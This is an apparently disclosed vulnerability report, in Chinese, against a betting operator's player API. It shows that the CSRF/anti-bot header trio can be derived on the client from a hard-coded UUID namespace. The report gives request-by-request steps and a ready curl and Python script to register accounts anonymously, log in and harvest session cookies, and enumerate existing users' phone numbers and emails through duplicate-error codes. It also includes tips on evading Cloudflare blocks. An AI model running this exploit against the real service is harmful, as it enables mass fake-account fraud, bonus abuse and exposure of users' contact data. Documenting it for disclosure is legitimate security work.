# 玩家 API「双提交令牌」可客户端推导 → 匿名注册 / 登录取会话 / 存在性枚举

## 0 前置
- 目标：`users-api.<operator-domain>` 上某租户的玩家 API（本例 TG 租户：`country=TG`、`group=g8`、`locale=fr`、`platform=desktop`、`currency=XOF`）。
- 零账号、零 Cookie、零 Turnstile、零短信/邮箱验证码。
- 只需 Python 标准库 `uuid`；可用 curl 手工复现。
- 请求带 `Origin`/`Referer: https://www.<operator-domain>` 更贴近前端（网关有 Origin 白名单，非白名单域直接 403）。

## 1 令牌推导规则（这就是全部漏洞）
```
NS = 1b671a64-40d5-491e-99b0-da01ff1f3341        # 固定命名空间，写死在前端
X-CLIENT-TOKEN    = uuid4()
X-XSRF-TOKEN-users = uuid5(NS, str(X-CLIENT-TOKEN))
X-SAH-DEVICE      = uuid4()
```
服务端不下发种子、不绑定会话、不校验来源，所以三个值纯客户端可算。
注意 XSRF 与 CLIENT-TOKEN 必须成对（uuid5 的 name 就是那个 uuid4 的字符串形式，带连字符）。

## 2 阴性对照（先证明门禁存在）
不带三件套：
```
POST /tg/v3/users/registration/full?country=TG&locale=fr&platform=desktop&group=g8
Content-Type: application/json
Origin: https://www.<operator-domain>
{...注册 body...}
→ HTTP/2 403 115B
{"timestamp":"...","status":403,"error":"Forbidden","path":"/v3/users/registration/full"}
```
拿到 403 才说明后面 201 是「绕过成功」，不是「本来就没有门禁」。

## 3 注册（匿名建真号）
```
POST /tg/v3/users/registration/full?country=TG&locale=fr&platform=desktop&group=g8
Content-Type: application/json
Origin: https://www.<operator-domain>
X-CLIENT-TOKEN: <uuid4>
X-XSRF-TOKEN-users: <uuid5(NS, <上面那个 uuid4>)>
X-SAH-DEVICE: <uuid4>

{"phoneNumber":{"prefix":"228","number":"<未注册手机号>"},
 "password":"<PASSWORD>","confirmPassword":"<PASSWORD>",
 "currency":"XOF","platform":"desktop",
 "firstName":"Artex","lastName":"Probe",
 "email":"<未注册邮箱>"}
→ HTTP/2 201 14B {"id":"84979"}
```
判据：201 + body 只有自增 id。id 是小整数，说明可直接推算/枚举相邻账号。

## 4 登录（同一套伪造头即换回有效会话）
```
POST /tg/v3/auth/login?country=TG&locale=fr&group=g8&platform=desktop
Content-Type: application/json
X-CLIENT-TOKEN / X-XSRF-TOKEN-users / X-SAH-DEVICE  （可重新生成一组）

{"login":"<prefix+number>","password":"<PASSWORD>"}
→ HTTP/2 200
Set-Cookie: __Secure_sah_id=<REDACTED>; Path=/tg; Domain=.<operator-domain>; Secure; HttpOnly; SameSite=Lax
Set-Cookie: EDITEC_USER_TOKEN=<JWT HS512, sub=<id>, COUNTRY=XX, CURRENCY=XXX, IP_ADDRESS=..., PROVIDER_TOKEN=...>
body: {"account":{"id":"84979","email":"...","phoneNumber":"...","kycStatus":"NONE"},"balance":{"currency":"XOF","withdrawable":0.00,...}}
```

## 5 会话验活
```
GET /tg/v3/users/me?country=TG&locale=fr&group=g8&platform=desktop
Cookie: __Secure_sah_id=<...>; EDITEC_USER_TOKEN=<...>
→ 200 {"account":{...},"balance":{...}}

GET /tg/v3/users/me/balance?...   同 Cookie → 200 90B {"currency":"XOF","numberOfFreeBets":0,...}
```
读不到 /users/me 就是伪造头或 Cookie 域不对（Path=/tg、Domain=.<operator-domain>，跨子域共用）。

## 6 存在性 oracle（同一注册接口）
复用已注册手机号 / 邮箱重发注册：
```
→ 400 47B {"status":400,"error":"PLAYER_DUPLICATE_PHONE"}
→ 400 47B {"status":400,"error":"PLAYER_DUPLICATE_EMAIL"}
```
错误码干净可区分（不泄露其他信息），可批量枚举存量用户的手机号/邮箱。
先注册自己的号码做正样本，再改一位数字测负样本，确认「已存在 vs 不存在」两态。

## 7 判据速查 / 失败常见原因
| 现象 | 原因 |
|---|---|
| 403 115B `{"status":403,"error":"Forbidden"}` | 三件套缺失；或 X-XSRF 不是 uuid5(NS, 那个 uuid4)；或 Origin 不在白名单 |
| 400 `PLAYER_DUPLICATE_PHONE` / `..._EMAIL` | 号码/邮箱已注册（本身即 oracle 命中） |
| 401 / 302 到登录 | 登录接口的租户参数（country/group/platform）与注册时不一致 |
| Cloudflare 5xx / 403 大页面 | 换出口 IP，别当已修复 |
| 403 且 path 少了 `/tg` 前缀 | 网关按前缀路由，前缀写错落到别的租户 |

## 8 影响面
- 反自动化/验证码/短信邮箱校验整层失效 → 可无限批量造号（博彩首充/奖金/邀请返佣滥用、AML 面）。
- 匿名手机号/邮箱存在性枚举。
- 服务端信任该 JWT（HS512，sub 为小整数自增 id），带 Cookie 即被当成本人，为后续凭据伪造 / IDOR 留入口。

## 9 最小 curl
```bash
BASE=https://users-api.<operator-domain>
QS='country=TG&locale=fr&platform=desktop&group=g8'
read CT XS DEV < <(python3 -c "
import uuid
NS=uuid.UUID('1b671a64-40d5-491e-99b0-da01ff1f3341')
ct=str(uuid.uuid4()); print(ct, uuid.uuid5(NS,ct), uuid.uuid4())")
H=(-H "Content-Type: application/json" -H "Origin: https://www.<operator-domain>"
   -H "X-CLIENT-TOKEN: $CT" -H "X-XSRF-TOKEN-users: $XS" -H "X-SAH-DEVICE: $DEV")

# 注册
curl -sk -X POST "$BASE/tg/v3/users/registration/full?$QS" "${H[@]}" \
  --data-binary '{"phoneNumber":{"prefix":"228","number":"<未注册号>"},"password":"<PASSWORD>","confirmPassword":"<PASSWORD>","currency":"XOF","platform":"desktop","firstName":"A","lastName":"B","email":"<未注册邮箱>"}'

# 登录取双 Cookie
curl -sk -X POST "$BASE/tg/v3/auth/login?country=TG&locale=fr&group=g8&platform=desktop" "${H[@]}" \
  -c cj.txt --data-binary '{"login":"228<号>","password":"<PASSWORD>"}'

# 验活
curl -sk "$BASE/tg/v3/users/me?$QS" -b cj.txt
```